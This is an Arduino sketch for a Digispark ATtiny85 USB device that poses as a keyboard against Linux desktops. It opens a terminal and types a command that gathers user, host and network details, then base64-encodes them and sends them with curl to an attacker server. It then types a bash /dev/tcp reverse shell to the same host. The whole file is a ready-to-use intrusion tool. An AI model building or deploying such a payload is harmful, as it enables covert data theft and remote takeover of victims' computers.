/*
 * ============================================================
 *  linux_revshell_exfil.ino
 *  Kart : Digispark ATtiny85 (16.5 MHz) / Micronucleus
 *  Hedef: Linux masaüstü (GNOME/KDE/XFCE, oturum açık)
 *
 *  Akış: Ctrl+Alt+T -> terminal ->
 *        (1) keşif çıktısı -> /tmp/i.txt -> base64 -> POST
 *        (2) bash -i >& /dev/tcp/HOST/PORT reverse shell
 *
 *  Exfil: /tmp/i.txt -> base64 -w0 -> curl -s -X POST --data-binary @-
 *  NOT  : Terminal kısayolu farklıysa (ör. Ctrl+Alt+T kapalı)
 *         TARGET_TERM_SHORTCUT bölümünü düzenle.
 * ============================================================
 */

#include <DigiKeyboard.h>
#include <avr/pgmspace.h>

/* ---------------- EXFIL SUNUCUSU ---------------- */
#define HOST "10.0.0.1"
#define PORT "4444"
#define ID   "lnx01"

/* ---------------- AYARLAR ---------------- */
#define STARTUP_WAIT_MS 3000UL
#define KEY_DELAY_MS    8UL
#define PRE_WAIT_MS     1200UL

/* (1) keşif -> dosya -> base64 -> POST
   bash -c '{ whoami; hostname; id; uname -a; ip a; } > /tmp/i.txt;
            base64 -w0 /tmp/i.txt | curl -s -X POST --data-binary @-
            http://HOST/u/ID'                                              */
const char CMD_EXFIL[] PROGMEM =
  "bash -c '{ whoami; hostname; id; uname -a; ip a; } > /tmp/i.txt; "
  "base64 -w0 /tmp/i.txt | curl -s -X POST --data-binary @- "
  "http://" HOST ":8080/u/" ID "'";

/* (2) reverse shell */
const char CMD_SHELL[] PROGMEM =
  "bash -i >& /dev/tcp/" HOST "/" PORT " 0>&1";

/* ---------------- YARDIMCILAR ---------------- */
static void typeP(const char *s) {
  char c;
  while ((c = (char)pgm_read_byte(s++))) {
    DigiKeyboard.print(c);
    DigiKeyboard.delay(KEY_DELAY_MS);
  }
}

static void runP(const char *s) {
  typeP(s);
  DigiKeyboard.delay(300);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

/* ---------------- ANA AKIŞ ---------------- */
void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(STARTUP_WAIT_MS);

  /* Ctrl+Alt+T -> terminal */
  DigiKeyboard.sendKeyStroke(KEY_T, MOD_CONTROL_LEFT | MOD_ALT_LEFT);
  DigiKeyboard.delay(PRE_WAIT_MS);

  /* 1) keşif + base64 + POST */
  runP(CMD_EXFIL);
  DigiKeyboard.delay(5000);

  /* 2) reverse shell */
  runP(CMD_SHELL);
}

void loop() {
  DigiKeyboard.delay(1000);
}
